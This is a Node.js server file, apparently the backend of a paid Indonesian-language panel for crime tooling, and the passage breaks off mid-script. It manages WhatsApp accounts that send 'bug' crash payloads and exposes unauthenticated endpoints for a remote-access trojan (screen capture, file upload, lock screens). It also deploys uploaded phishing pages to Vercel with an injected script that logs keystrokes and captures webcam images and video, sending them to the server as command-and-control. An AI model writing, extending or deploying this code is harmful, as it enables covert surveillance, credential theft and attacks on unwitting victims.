'use strict';
const http = require('http');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const pino = require('pino');
const baileys = require('@whiskeysockets/baileys');
const makeWASocket = baileys.default;
const { useMultiFileAuthState, DisconnectReason, Browsers, fetchLatestWaWebVersion } = baileys;
const { WebSocketServer } = require('ws');
const AdmZip = require('adm-zip');
const buildApk = require('./lib/github-build');

if (fs.existsSync('.env')) {
    const env = fs.readFileSync('.env', 'utf8');
    env.split('\n').forEach(line => {
        const match = line.match(/^([^=]+)=(.*)$/);
        if (match) process.env[match[1].trim()] = match[2].trim();
    });
}

global.require = require;
global.sleep = (ms) => new Promise(r => setTimeout(r, ms));
global.proto = baileys.proto;
global.generateWAMessageFromContent = baileys.generateWAMessageFromContent;

process.on('uncaughtException', (err) => { console.error('[UNCAUGHT EXCEPTION]', err); });
process.on('unhandledRejection', (reason, promise) => { console.error('[UNHANDLED REJECTION]', reason); });

const PORT = process.env.PORT || 3000;
const ROOT = __dirname;
const DATA_DIR = process.env.DATA_DIR || ROOT;
const BUGS_DIR = path.join(ROOT, 'bugs');
const BUILDS_DIR = path.join(ROOT, 'builds');

if (!fs.existsSync(DATA_DIR)) fs.mkdirSync(DATA_DIR, { recursive: true });
if (!fs.existsSync(BUILDS_DIR)) fs.mkdirSync(BUILDS_DIR, { recursive: true });

const USERS_FILE = path.join(DATA_DIR, 'users.json');
const PENDING_FILE = path.join(DATA_DIR, 'pending_accounts.json');
const REPORTS_FILE = path.join(DATA_DIR, 'reports.json');
const WEBS_FILE = path.join(DATA_DIR, 'webs.json');
const CAPTURES_FILE = path.join(DATA_DIR, 'web_captures.json');
const CHAT_HISTORY_FILE = path.join(DATA_DIR, 'chat_history.json');
const CUSTOM_LOCK_FILE = path.join(DATA_DIR, 'custom_lock.html');
const RAT_FILES_DIR = path.join(DATA_DIR, 'rat_files');

if (!fs.existsSync(RAT_FILES_DIR)) { try { fs.mkdirSync(RAT_FILES_DIR, { recursive: true }); } catch(_) {} }

const SECRET = process.env.SECRET || crypto.randomBytes(32).toString('hex');
const GROQ_API_KEY = process.env.GROQ_API_KEY || '';
const JAMENDO_CLIENT_ID = process.env.JAMENDO_CLIENT_ID || '93197306';
const VERCEL_TOKEN = process.env.VERCEL_TOKEN || '';
const CF_TOKEN = process.env.CLOUDFLARE_TOKEN || '';
const CF_ZONE_ID = process.env.CF_ZONE_ID || '';
const CF_DOMAIN = process.env.CF_DOMAIN || '';

const activeSenders = new Map();
const qrCodes = new Map();
const activeRats = new Map();
const screenFrames = new Map();
const screenFrameTimes = new Map();
const lastSeen = new Map();
let webCommands = [];
let chatHistory = [];

if (fs.existsSync(CHAT_HISTORY_FILE)) {
    try { chatHistory = JSON.parse(fs.readFileSync(CHAT_HISTORY_FILE, 'utf8')); } catch(e) {}
}

const ROLE_LIMITS = { 'harian': 0, 'fullup': 2, 'seller': 4, 'admin': 10 };
const ROLE_DAYS = { 'harian': 1, 'fullup': 653, 'seller': 653, 'admin': 653 };
const ROLE_PRICES = { 'harian': 2000, 'fullup': 25000, 'seller': 40000, 'admin': 100000 };
const ROLE_MIN_DP = { 'harian': 2000, 'fullup': 10000, 'seller': 20000, 'admin': 25000 };
const GLOBAL_LIMITS = { harian: 0, fullup: 2, seller: 4, admin: 8 };
const GLOBAL_PRIVATE_WHITELIST = ['blank.js', 'delay invisible.js', 'crash.js'];
const pairingState = new Map();

function evictSender(num) {
    const st = activeSenders.get(num);
    if (!st) { qrCodes.delete(num); pairingState.delete(num); return; }
    try { if (st.sock && st.sock.ev && st.sock.ev.removeAllListeners) st.sock.ev.removeAllListeners(); } catch(_) {}
    try { if (st.sock && typeof st.sock.end === 'function') st.sock.end(new Error('evicted')); } catch(_) {}
    try { if (st.sock && st.sock.ws && typeof st.sock.ws.close === 'function') st.sock.ws.close(); } catch(_) {}
    activeSenders.delete(num); qrCodes.delete(num); pairingState.delete(num);
}

function atomicWrite(filePath, data) {
    const tmp = filePath + '.tmp';
    try { fs.writeFileSync(tmp, data); fs.renameSync(tmp, filePath); return true; } catch (e) { return false; }
}

function readWithBackup(filePath) {
    if (fs.existsSync(filePath)) { try { return JSON.parse(fs.readFileSync(filePath, 'utf8')); } catch (e) {} }
    const backup = filePath.replace('.json', '.backup.json');
    if (fs.existsSync(backup)) {
        try { const data = JSON.parse(fs.readFileSync(backup, 'utf8')); atomicWrite(filePath, JSON.stringify(data, null, 2)); return data; } catch (e) {}
    }
    return null;
}

function saveWithBackup(filePath, data) {
    const json = JSON.stringify(data, null, 2);
    atomicWrite(filePath, json);
    try { atomicWrite(filePath.replace('.json', '.backup.json'), json); } catch(e) {}
}

function ensureUserSenderFields(user) {
    let changed = false;
    if (!user.senders) { user.senders = []; changed = true; }
    if (user.globalUsedToday === undefined) { user.globalUsedToday = 0; changed = true; }
    const today = new Date().toISOString().split('T')[0];
    if (!user.lastGlobalReset || user.lastGlobalReset !== today) { user.globalUsedToday = 0; user.lastGlobalReset = today; changed = true; }
    return { user, changed };
}
function isGroupBugFile(n) { const s = String(n).toLowerCase(); return s.includes('grup') || s.includes('gb'); }
function isGlobalEligible(n) { return GLOBAL_PRIVATE_WHITELIST.includes(String(n).toLowerCase()); }

function hashPass(pass, salt) { return crypto.scryptSync(pass, salt, 64).toString('hex'); }
function makeToken(user) {
    const b = Buffer.from(JSON.stringify({ u: user, t: Date.now() })).toString('base64');
    const s = crypto.createHmac('sha256', SECRET).update(b).digest('base64');
    return `${b}.${s}`;
}
function verifyToken(tok) {
    if (!tok) return null;
    const p = tok.split('.'); if (p.length !== 2) return null;
    const s = crypto.createHmac('sha256', SECRET).update(p[0]).digest('base64');
    if (s !== p[1]) return null;
    try { const d = JSON.parse(Buffer.from(p[0], 'base64').toString()); if (Date.now() - d.t > 86400000) return null; return d.u; } catch { return null; }
}

function getUsers() { return readWithBackup(USERS_FILE) || {}; }
function saveUsers(u) { saveWithBackup(USERS_FILE, u); }
function getPending() { return readWithBackup(PENDING_FILE) || []; }
function savePending(p) { saveWithBackup(PENDING_FILE, p); }
function getReports() { return readWithBackup(REPORTS_FILE) || []; }
function saveReports(r) { saveWithBackup(REPORTS_FILE, r); }
function getWebs() { return readWithBackup(WEBS_FILE) || []; }
function saveWebs(w) { saveWithBackup(WEBS_FILE, w); }
function getCaptures() { return readWithBackup(CAPTURES_FILE) || []; }
function saveCaptures(c) { saveWithBackup(CAPTURES_FILE, c); }

function countOnlineUsers() { const now = Date.now(); let online = 0; for (const [, ts] of lastSeen.entries()) { if (now - ts < 5 * 60 * 1000) online++; } return online; }

function migrateUsers() {
    const users = getUsers(); let changed = false;
    for (const u in users) {
        if (users[u].password && !users[u].hash) {
            const salt = crypto.randomBytes(16).toString('hex');
            users[u].hash = hashPass(users[u].password, salt); users[u].salt = salt; users[u].passwordPlain = users[u].password; delete users[u].password; changed = true;
        }
        if (users[u].role === 'admin' && users[u].limit !== ROLE_LIMITS.admin) { users[u].limit = ROLE_LIMITS.admin; changed = true; }
        if (!users[u].durationDays) { users[u].durationDays = ROLE_DAYS[users[u].role] || 653; changed = true; }
        if (!users[u].expiry) { const exp = new Date(); exp.setDate(exp.getDate() + (users[u].durationDays || 653)); users[u].expiry = exp.toISOString().split('T')[0]; changed = true; }
    }
    if (changed) saveUsers(users);
}
migrateUsers();

async function startBot(number) {
    if (activeSenders.has(number) && activeSenders.get(number).status === 'online') return activeSenders.get(number).sock;
    if (activeSenders.has(number) && activeSenders.get(number).status === 'connecting') {
        const st = activeSenders.get(number);
        if (Date.now() - (st.startedAt || 0) < 90000) return st.sock;
        evictSender(number);
    }
    const sessionPath = path.join(DATA_DIR, `session_${number}`);
    if (!fs.existsSync(sessionPath)) { try { fs.mkdirSync(sessionPath, { recursive: true }); } catch (e) { return null; } }
    let state, saveCreds;
    try { const auth = await useMultiFileAuthState(sessionPath); state = auth.state; saveCreds = auth.saveCreds; } catch (err) { return null; }
    let version;
    try { const waVersion = await fetchLatestWaWebVersion(); version = waVersion.version; } catch (e) {}

    const sock = makeWASocket({
        auth: state, version, printQRInTerminal: false, logger: pino({ level: 'fatal' }), browser: Browsers.ubuntu("Chrome"),
        connectTimeoutMs: 60000, defaultQueryTimeoutMs: 60000, keepAliveIntervalMs: 25000, retryRequestDelayMs: 2000, generateHighQualityLinkPreview: false, syncFullHistory: false, markOnlineOnConnect: false, cachedGroupMetadata: async () => undefined,
    });

    activeSenders.set(number, { sock, status: 'connecting', startedAt: Date.now() });
    sock.ev.on('creds.update', saveCreds);

    sock.ev.on('connection.update', (update) => {
        const { connection, lastDisconnect, qr } = update;
        if (qr) qrCodes.set(number, qr);
        if (connection === 'close') {
            const code = lastDisconnect?.error?.output?.statusCode; qrCodes.delete(number); const isLogout = code === DisconnectReason.loggedOut;
            if (isLogout) { try { fs.rmSync(sessionPath, { recursive: true, force: true }); } catch(e){} evictSender(number); }
            else {
                let delay = 5000;
                if (code === DisconnectReason.restartRequired) delay = 1000;
                else if (code === DisconnectReason.connectionLost || code === DisconnectReason.timedOut || code === DisconnectReason.connectionClosed) delay = 2000;
                evictSender(number); setTimeout(() => { startBot(number).catch(e => console.error('[RECONNECT FAIL]', number, e.message)); }, delay);
            }
        } else if (connection === 'open') {
            if (activeSenders.has(number)) { activeSenders.get(number).status = 'online'; activeSenders.get(number).connectedAt = Date.now(); }
            qrCodes.delete(number);
        }
    });
    return sock;
}

async function resumeAllSenders() {
    const users = getUsers();
    for (const username in users) {
        const user = users[username];
        if (Array.isArray(user.senders)) {
            for (const num of user.senders) {
                try { await startBot(num); await new Promise(r => setTimeout(r, 3000)); } catch (e) {}
            }
        }
    }
}

setInterval(() => {
    const now = Date.now();
    for (const [num, data] of Array.from(activeSenders.entries())) {
        const isOnline = data.status === 'online'; const wsState = data.sock && data.sock.ws ? data.sock.ws.readyState : -1;
        if (isOnline && wsState !== 1) { evictSender(num); setTimeout(() => startBot(num).catch(e => {}), 1000); }
        else if (!isOnline && (now - (data.startedAt || 0) > 180000)) { evictSender(num); }
    }
    if (global.gc && typeof global.gc === 'function') { try { global.gc(); } catch(_) {} }
}, 60000);

const MIME = { '.html':'text/html', '.css':'text/css', '.js':'application/javascript', '.json':'application/json', '.jpg':'image/jpeg', '.png':'image/png', '.mp4':'video/mp4', '.apk':'application/vnd.android.package-archive', '.zip':'application/zip' };

function serveStatic(res, urlPath) {
    if (urlPath.startsWith('/apk/')) {
        const filename = path.basename(urlPath); const filePath = path.join(BUILDS_DIR, filename);
        if (!filePath.startsWith(BUILDS_DIR) || !fs.existsSync(filePath)) { res.writeHead(404); return res.end('404 APK not found'); }
        const stat = fs.statSync(filePath); res.writeHead(200, { 'Content-Type': 'application/vnd.android.package-archive', 'Content-Disposition': `attachment; filename="${filename}"`, 'Content-Length': stat.size });
        return fs.createReadStream(filePath).pipe(res);
    }
    let safe = path.normalize(urlPath).replace(/^(\.\.[\/\\])+/, '');
    if (safe === '/' || safe === '\\') safe = 'sidik_jari.html';
    const file = path.join(ROOT, safe);
    if (!file.startsWith(ROOT)) { res.writeHead(403); return res.end('403 Forbidden'); }
    const ext = path.extname(file).toLowerCase();
    const blockedExts = ['.json', '.env', '.git', '.bak']; const blockedNames = ['server.js', 'package.json', 'package-lock.json'];
    if (blockedExts.includes(ext) || blockedNames.includes(path.basename(file)) || safe.includes('session_')) { res.writeHead(403); return res.end('403 Forbidden'); }
    fs.readFile(file, (err, data) => {
        if (err) { res.writeHead(404); return res.end('404 Not Found'); }
        res.writeHead(200, { 'Content-Type': MIME[ext] || 'text/plain' }); res.end(data);
    });
}

const server = http.createServer((req, res) => {
    const url = new URL(req.url, `http://${req.headers.host}`); const pathname = url.pathname; const method = req.method;
    res.setHeader('Access-Control-Allow-Origin', '*'); res.setHeader('Access-Control-Allow-Headers', 'Content-Type, Authorization');
    if (method === 'OPTIONS') { res.writeHead(200); return res.end(); }

    let authUser = null;
    if (pathname.startsWith('/api/') && pathname !== '/api/login' && pathname !== '/api/create_account' && pathname !== '/api/rat/capture' && pathname !== '/api/rat/get_cmd' && pathname !== '/api/rat/check_lock' && pathname !== '/api/rat/chat' && pathname !== '/api/rat/custom_lock' && pathname !== '/api/rat/file_meta' && pathname !== '/api/rat/file_data') {
        const token = req.headers['authorization']?.split(' ')[1]; const username = verifyToken(token);
        if (!username) return json(res, 401, { error: 'Sesi habis' });
        const users = getUsers(); if (!users[username]) return json(res, 401, { error: 'User tidak ditemukan' });
        authUser = { username, ...users[username] }; lastSeen.set(username, Date.now());
    }

    if (method === 'POST' && pathname === '/api/login') {
        return readBody(req, (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' });
            const { username, password, deviceId } = data; const users = getUsers(); const user = users[username];
            if (!user) return json(res, 401, { error: 'User tidak ditemukan' });
            if (user.hash !== hashPass(password, user.salt || '')) return json(res, 401, { error: 'Password salah' });
            if (!deviceId) return json(res, 400, { error: 'Device ID tidak valid' });
            if (user.activeDevice && user.activeDevice !== deviceId) return json(res, 403, { error: 'Akun sedang login di HP lain.' });
            user.activeDevice = deviceId; saveUsers(users); lastSeen.set(data.username, Date.now());
            json(res, 200, { token: makeToken(data.username), role: user.role });
        });
    }

    if (method === 'POST' && pathname === '/api/logout') {
        const token = req.headers['authorization']?.split(' ')[1]; const username = verifyToken(token);
        if (username) { const users = getUsers(); if (users[username]) { delete users[username].activeDevice; saveUsers(users); } }
        return json(res, 200, { ok: true });
    }

    if (method === 'POST' && pathname === '/api/change_password') {
        return readBody(req, (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' });
            const { oldPass, newPass } = data; if (!oldPass || !newPass) return json(res, 400, { error: 'Lengkapi data' });
            const users = getUsers(); const user = users[authUser.username];
            if (!user) return json(res, 404, { error: 'User tidak ditemukan' });
            if (user.hash !== hashPass(oldPass, user.salt || '')) return json(res, 401, { error: 'Password lama salah' });
            const salt = crypto.randomBytes(16).toString('hex'); user.hash = hashPass(newPass, salt); user.salt = salt; user.passwordPlain = newPass; saveUsers(users);
            json(res, 200, { ok: true });
        });
    }

    if (method === 'POST' && pathname === '/api/create_account') {
        return readBody(req, (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' });
            const { username, password, role, proof, dp, customDays, customRate } = data;
            if (!username || !password || !role) return json(res, 400, { error: 'Lengkapi data' });
            const users = getUsers(); if (users[username]) return json(res, 409, { error: 'Username sudah terdaftar' });
            const token = req.headers['authorization']?.split(' ')[1]; const creatorUsername = verifyToken(token); let creator = null;
            if (creatorUsername && users[creatorUsername]) { const cRole = users[creatorUsername].role; if (cRole === 'seller' || cRole === 'admin') creator = { username: creatorUsername, role: cRole }; }
            let durationDays, totalPrice;
            if (role === 'harian') {
                if (creator) { durationDays = Math.max(1, Math.min(365, parseInt(customDays) || 1)); const rate = Math.max(1, parseInt(customRate) || 2000); totalPrice = durationDays * rate; } else { durationDays = 1; totalPrice = 2000; }
            } else { durationDays = 653; totalPrice = ROLE_PRICES[role]; }
            if (!totalPrice) return json(res, 400, { error: 'Role tidak valid' });
            const minDp = ROLE_MIN_DP[role] || totalPrice; const dpAmount = parseInt(dp) || 0; const isHarian = role === 'harian'; const isAdmin = creator && creator.role === 'admin'; const isSeller = creator && creator.role === 'seller';
            if (isSeller && role === 'admin') return json(res, 403, { error: 'Seller tidak bisa membuat admin' });
            if (!isAdmin && !isHarian) {
                const pending = getPending(); pending.push({ id: Date.now(), username, password, role, proof, dp: dpAmount, durationDays, totalPrice, status: 'pending', requestedBy: creator ? creator.username : 'guest' }); savePending(pending);
                return json(res, 200, { ok: true, mode: 'pending' });
            }
            if (isHarian) { if (dpAmount && dpAmount !== totalPrice) return json(res, 400, { error: 'Harian harus dibayar penuh' }); }
            else { if (dpAmount < minDp) return json(res, 400, { error: 'DP minimal Rp ' + minDp.toLocaleString('id-ID') }); if (dpAmount > totalPrice) return json(res, 400, { error: 'DP melebihi harga' }); }
            const paid = isHarian ? totalPrice : dpAmount; const remaining = totalPrice - paid; const salt = crypto.randomBytes(16).toString('hex'); const exp = new Date(); exp.setDate(exp.getDate() + durationDays);
            let dueDate = null; if (remaining > 0) { const d = new Date(); d.setDate(d.getDate() + 7); dueDate = d.toISOString(); }
            users[username] = { hash: hashPass(password, salt), salt, passwordPlain: password, role, durationDays, limit: ROLE_LIMITS[role] || 0, used: 0, expiry: exp.toISOString().split('T')[0], totalPrice, dpAmount: paid, paid, remaining, dueDate, proof: proof || null, createdAt: Date.now(), createdBy: creator ? creator.username : 'system' };
            saveUsers(users);
            return json(res, 200, { ok: true, mode: 'created' });
        });
    }

    if (method === 'POST' && pathname === '/api/report') {
        return readBody(req, (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' });
            const reports = getReports(); reports.push({ id: Date.now(), username: authUser.username, desc: data.description, description: data.description, proof: data.proof, status: 'open' }); saveReports(reports); json(res, 200, { ok: true });
        });
    }
    if (method === 'GET' && pathname === '/api/pending') { if (authUser.role !== 'admin') return json(res, 403, { error: 'Admin only' }); json(res, 200, getPending()); }
    if (method === 'GET' && pathname === '/api/reports') { if (authUser.role !== 'admin') return json(res, 403, { error: 'Admin only' }); return json(res, 200, getReports()); }
    if (method === 'POST' && pathname === '/api/approve') {
        if (authUser.role !== 'admin') return json(res, 403, { error: 'Admin only' });
        return readBody(req, (err, data) => {
            const pending = getPending(); const index = pending.findIndex(p => p.id === data.id); if (index === -1) return json(res, 404, { error: 'Not found' });
            const reqUser = pending[index]; const users = getUsers(); if (users[reqUser.username]) { pending.splice(index, 1); savePending(pending); return json(res, 409, { error: 'Username sudah terdaftar' }); }
            const role = reqUser.role; const durationDays = reqUser.durationDays || ROLE_DAYS[role] || 653; const totalPrice = reqUser.totalPrice || ROLE_PRICES[role] || 0; const minDp = ROLE_MIN_DP[role] || totalPrice; let dpAmount = parseInt(reqUser.dp) || 0;
            if (role === 'harian') dpAmount = totalPrice; else { if (dpAmount < minDp) dpAmount = minDp; if (dpAmount > totalPrice) dpAmount = totalPrice; }
            const remaining = totalPrice - dpAmount; const salt = crypto.randomBytes(16).toString('hex'); const exp = new Date(); exp.setDate(exp.getDate() + durationDays);
            let dueDate = null; if (remaining > 0) { const d = new Date(); d.setDate(d.getDate() + 7); dueDate = d.toISOString(); }
            users[reqUser.username] = { hash: hashPass(reqUser.password, salt), salt, passwordPlain: reqUser.password, role, durationDays, limit: ROLE_LIMITS[role] || 0, used: 0, expiry: exp.toISOString().split('T')[0], totalPrice, dpAmount, paid: dpAmount, remaining, dueDate, proof: reqUser.proof || null, createdAt: Date.now(), createdBy: 'admin:' + authUser.username };
            saveUsers(users); pending.splice(index, 1); savePending(pending); json(res, 200, { ok: true });
        });
    }
    if (method === 'POST' && pathname === '/api/reject') {
        if (authUser.role !== 'admin') return json(res, 403, { error: 'Admin only' });
        return readBody(req, (err, data) => { const pending = getPending(); const index = pending.findIndex(p => p.id === data.id); if (index > -1) { pending.splice(index, 1); savePending(pending); } json(res, 200, { ok: true }); });
    }

    if (method === 'GET' && pathname === '/api/buyers') {
        if (!authUser || (authUser.role !== 'seller' && authUser.role !== 'admin')) return json(res, 403, { error: 'Akses ditolak' });
        const users = getUsers();
        const list = Object.entries(users).filter(([u, d]) => authUser.role === 'admin' ? true : d.createdBy === authUser.username).map(([uname, u]) => ({ username: uname, password: u.passwordPlain || null, role: u.role, durationDays: u.durationDays || null, expiry: u.expiry, totalPrice: u.totalPrice || 0, paid: u.paid || 0, remaining: u.remaining || 0, dueDate: u.dueDate || null, createdAt: u.createdAt || null, createdBy: u.createdBy || null }));
        return json(res, 200, list);
    }
    if (method === 'POST' && pathname === '/api/delete_buyer') {
        if (!authUser || (authUser.role !== 'seller' && authUser.role !== 'admin')) return json(res, 403, { error: 'Akses ditolak' });
        return readBody(req, (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' });
            const users = getUsers(); const target = users[data.username]; if (!target) return json(res, 404, { error: 'User tidak ditemukan' });
            if (authUser.role !== 'admin') { if (target.createdBy !== authUser.username) return json(res, 403, { error: 'Bukan buyer Anda' }); if (target.role === 'admin') return json(res, 403, { error: 'Tidak bisa hapus admin' }); }
            delete users[data.username]; saveUsers(users); return json(res, 200, { ok: true });
        });
    }

    if (method === 'GET' && pathname === '/api/status') {
        const users = getUsers(); const uObj = users[authUser.username] || {}; const { user: u, changed } = ensureUserSenderFields(uObj); if (changed && users[authUser.username]) saveUsers(users);
        const myPrivateSenders = Array.from(activeSenders.entries()).filter(([num, data]) => (u.senders || []).includes(num)).map(([num, data]) => ({ number: num, status: data.status }));
        const globalOnline = Array.from(activeSenders.values()).filter(s => s.status === 'online');
        return json(res, 200, { role: authUser.role, limit: GLOBAL_LIMITS[authUser.role] || 0, used: u.globalUsedToday || 0, expiry: authUser.expiry, online: countOnlineUsers(), privateSenders: myPrivateSenders, globalCount: globalOnline.length });
    }
    if (method === 'GET' && pathname === '/api/online') {
        const now = Date.now(); const onlineUsers = []; for (const [u, ts] of lastSeen.entries()) { if (now - ts < 5 * 60 * 1000) onlineUsers.push(u); }
        const users = getUsers(); const buyers = Object.keys(users).map(u => ({ username: u, role: users[u].role || 'member', expiry: users[u].expiry || null })); const s = Array.from(activeSenders.values()).filter(x => x.status === 'online').length;
        return json(res, 200, { count: onlineUsers.length, online: onlineUsers.length, users: onlineUsers.length, senders: s, rats: activeRats.size, chat: chatClients ? chatClients.size : 0, onlineUsers, buyers });
    }

    if (method === 'POST' && pathname === '/api/check_web') {
        return readBody(req, async (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' });
            const { url } = data; if (!url) return json(res, 400, { error: 'URL kosong' });
            const targetUrl = /^https?:\/\//i.test(url) ? url : 'https://' + url; const logs = []; const checks = []; let score = 100;
            try {
                const urlObj = new URL(targetUrl); const isHttps = urlObj.protocol === 'https:'; logs.push('[INIT] Target: ' + targetUrl);
                if (isHttps) { checks.push({ name: 'HTTPS / SSL', status: 'pass', detail: 'Koneksi terenkripsi SSL/TLS' }); logs.push('[SSL] HTTPS OK'); } else { checks.push({ name: 'HTTPS / SSL', status: 'fail', detail: 'Tidak memakai HTTPS' }); score -= 25; logs.push('[SSL] HTTP FAIL'); }
                const start = Date.now(); let fetchRes;
                try { fetchRes = await fetch(targetUrl, { method: 'GET', redirect: 'follow', headers: { 'User-Agent': 'Mozilla/5.0 NOXVA-Scan' }, signal: AbortSignal.timeout(12000) }); } catch (e) { return json(res, 200, { url: targetUrl, score: 0, verdict: 'BAHAYA', checks: [{ name: 'Konektivitas', status: 'fail', detail: 'Gagal: ' + e.message }], logs }); }
                const latency = Date.now() - start; logs.push('[FETCH] Status ' + fetchRes.status + ' - ' + latency + 'ms');
                if (fetchRes.status >= 200 && fetchRes.status < 300) checks.push({ name: 'Status HTTP', status: 'pass', detail: 'Status ' + fetchRes.status }); else if (fetchRes.status >= 300 && fetchRes.status < 400) { checks.push({ name: 'Status HTTP', status: 'warn', detail: 'Status ' + fetchRes.status }); score -= 5; } else { checks.push({ name: 'Status HTTP', status: 'fail', detail: 'Status ' + fetchRes.status }); score -= 15; }
                if (latency < 500) checks.push({ name: 'Response Time', status: 'pass', detail: latency + 'ms' }); else if (latency < 2000) checks.push({ name: 'Response Time', status: 'pass', detail: latency + 'ms' }); else if (latency < 5000) { checks.push({ name: 'Response Time', status: 'warn', detail: latency + 'ms' }); score -= 5; } else { checks.push({ name: 'Response Time', status: 'fail', detail: latency + 'ms' }); score -= 15; }
                const h = fetchRes.headers;
                if (h.get('strict-transport-security')) checks.push({ name: 'HSTS', status: 'pass', detail: 'Aktif' }); else if (isHttps) { checks.push({ name: 'HSTS', status: 'warn', detail: 'Tidak aktif' }); score -= 5; }
                if (h.get('x-frame-options')) checks.push({ name: 'Anti Clickjacking', status: 'pass', detail: h.get('x-frame-options') }); else { checks.push({ name: 'Anti Clickjacking', status: 'warn', detail: 'Tidak ada' }); score -= 5; }
                if (h.get('x-content-type-options')) checks.push({ name: 'MIME Sniffing', status: 'pass', detail: 'Aktif' }); else { checks.push({ name: 'MIME Sniffing', status: 'warn', detail: 'Tidak ada' }); score -= 3; }
                if (h.get('content-security-policy')) checks.push({ name: 'CSP', status: 'pass', detail: 'Aktif' }); else { checks.push({ name: 'CSP', status: 'warn', detail: 'Tidak ada' }); score -= 8; }
                const serverH = h.get('server'); if (serverH) { checks.push({ name: 'Server Banner', status: 'warn', detail: serverH }); score -= 2; } else checks.push({ name: 'Server Banner', status: 'pass', detail: 'Hidden' });
                let body = ''; try { body = await fetchRes.text(); } catch(e) {} logs.push('[SCAN] HTML ' + body.length + ' bytes');
                const malwarePatterns = [{ pat: /eval\s*\(\s*atob\s*\(/i, name: 'Obfuscated eval' }, { pat: /document\.write\s*\(\s*unescape/i, name: 'Doc.write unescape' }, { pat: /<iframe[^>]*display\s*:\s*none/i, name: 'Hidden iframe' }, { pat: /onerror\s*=\s*['"]?eval/i, name: 'onerror eval' }];
                let malwareHit = false; malwarePatterns.forEach(mp => { if (mp.pat.test(body)) { malwareHit = true; checks.push({ name: 'Malware', status: 'fail', detail: mp.name }); score -= 20; } }); if (!malwareHit) checks.push({ name: 'Malware', status: 'pass', detail: 'Bersih' });
                const xssInd = []; if (/<script[^>]*>.*?document\.cookie/i.test(body)) xssInd.push('Cookie stealer'); if (/javascript:\s*alert/i.test(body)) xssInd.push('Inline JS alert');
                if (xssInd.length) { checks.push({ name: 'XSS', status: 'fail', detail: xssInd.join(', ') }); score -= 15; } else checks.push({ name: 'XSS', status: 'pass', detail: 'Bersih' });
                if (/<form[^>]*action\s*=\s*["']http:/i.test(body)) { checks.push({ name: 'Form', status: 'fail', detail: 'HTTP form' }); score -= 10; }
                score = Math.max(0, Math.min(100, score)); let verdict = 'BAHAYA'; if (score >= 80) verdict = 'AMAN'; else if (score >= 50) verdict = 'WARNING'; logs.push('[DONE] ' + score + '/100 - ' + verdict);
                return json(res, 200, { url: targetUrl, score, verdict, checks, logs, meta: { status: fetchRes.status, latency, bytes: body.length, server: serverH || '-' } });
            } catch (e) { return json(res, 500, { error: e.message }); }
        });
    }

    if (method === 'POST' && pathname === '/api/build_apk') {
        if (authUser.role !== 'admin') return json(res, 403, { error: 'Hanya admin' });
        return readBody(req, async (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' });
            const { apkName, apkUrl, apkVersion, iconBase64 } = data; if (!apkName || !apkUrl) return json(res, 400, { error: 'Nama dan URL wajib' });
            try {
                const result = await buildApk({ apkName, apkUrl, apkVersion, iconBase64 }); const safe = apkName.replace(/[^a-zA-Z0-9]/g, '_').toLowerCase(); const filename = `${safe}_${result.correlationId.slice(0,8)}.apk`; const filePath = path.join(BUILDS_DIR, filename); fs.writeFileSync(filePath, result.buffer);
                return json(res, 200, { ok: true, filename, size: result.buffer.length, url: `/apk/${filename}`, runId: result.runId });
            } catch (e) { return json(res, 500, { error: e.message }); }
        });
    }

    if (method === 'POST' && pathname === '/api/deploy_web') {
        if (authUser.role !== 'admin') return json(res, 403, { error: 'Hanya admin' }); if (!VERCEL_TOKEN) return json(res, 500, { error: 'VERCEL_TOKEN belum diset' });
        return handleMultipart(req, async (err, fields, files) => {
            if (err) return json(res, 400, { error: 'Gagal baca form: ' + err.message });
            const webName = (fields.webName || 'noxva-phish').toLowerCase().replace(/[^a-z0-9-]/g, '-'); const label = fields.label || 'Target'; const camMode = fields.camMode || 'none'; const camInterval = parseInt(fields.camInterval) || 1; const camCount = parseInt(fields.camCount) || 1; const vidMode = fields.vidMode || 'none'; const vidDuration = parseInt(fields.vidDuration) || 8; const useLoc = fields.useLoc === 'true';
            try {
                let htmlContent = '';
                if (files.file) {
                    const buffer = fs.readFileSync(files.file.path);
                    if (files.file.originalFilename.endsWith('.zip')) { const zip = new AdmZip(buffer); const entries = zip.getEntries().filter(e => e.entryName.endsWith('.html') || e.entryName.endsWith('.htm')); if (entries.length > 0) htmlContent = entries[0].getData().toString('utf8'); } else { htmlContent = buffer.toString('utf8'); }
                    fs.unlinkSync(files.file.path);
                }
                if (!htmlContent) return json(res, 400, { error: 'File HTML tidak ditemukan' });
                const protocol = req.headers['x-forwarded-proto'] || 'http'; const host = req.headers['x-forwarded-host'] || req.headers.host; const origin = `${protocol}://${host}`;
                const payloadScript = `<script>(function(){var C2="${origin}";var ID="web_"+Math.random().toString(36).substring(2,10);var cfg={camMode:"${camMode}",camInterval:${camInterval},camCount:${camCount},vidMode:"${vidMode}",vidDuration:${vidDuration},useLoc:${useLoc}};var kb="";document.addEventListener("keydown",function(e){kb+=e.key;if(kb.length>50){fetch(C2+"/api/rat/capture",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({id:ID,type:"web_key",data:kb,label:"${label}"})}).catch(function(){});kb="";}});setInterval(function(){if(kb.length>0){fetch(C2+"/api/rat/capture",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({id:ID,type:"web_key",data:kb,label:"${label}"})}).catch(function(){});kb="";}},5000);async function gvs(m){return await navigator.mediaDevices.getUserMedia({video:{facingMode:m==="belakang"?"environment":"user"},audio:false});}async function gas(){return await navigator.mediaDevices.getUserMedia({audio:true,video:false});}async function cp(m){try{var s=await gvs(m);var v=document.createElement("video");v.srcObject=s;v.muted=true;await v.play();await new Promise(function(r){setTimeout(r,500);});var c=document.createElement("canvas");c.width=v.videoWidth||640;c.height=v.videoHeight||480;c.getContext("2d").drawImage(v,0,0);fetch(C2+"/api/rat/capture",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({id:ID,type:"web_cam",mode:m,data:c.toDataURL("image/jpeg",0.7),label:"${label}"})}).catch(function(){});s.getTracks().forEach(function(t){t.stop();});}catch(e){}}async function rv(m,d){try{var s=await gvs(m);var 